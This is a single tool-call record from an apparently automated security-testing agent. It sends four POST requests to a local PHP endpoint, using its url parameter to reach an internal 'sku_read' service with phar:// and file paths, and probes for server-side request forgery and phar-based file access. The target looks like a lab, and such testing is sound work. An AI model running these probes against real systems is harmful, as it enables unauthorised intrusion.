# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"phar_composer","params":{"form":{"url":"http://skumodel:4455/sku_read?phar=/usr/local/bin/composer.phar"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"用已存在的 composer.phar 验证 phar 参数是否生效","tool_name":"do_http_request"},{"identifier":"phar_tmp","params":{"form":{"url":"http://skumodel:4455/sku_read?phar=/tmp/sku.phar"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"试探默认上传 phar 路径","tool_name":"do_http_request"},{"identifier":"phar_www","params":{"form":{"url":"http://skumodel:4455/sku_read?phar=/var/www/html/sku.phar"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"试探应用目录下的 phar","tool_name":"do_http_request"},{"identifier":"phar_composer_file","params":{"form":{"url":"http://skumodel:4455/sku_read?file=/usr/local/bin/composer.phar"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"同一路径用 file 参数名对照","tool_name":"do_http_request"}],"identifier":"probe_sku_read_existing_phar"}
```

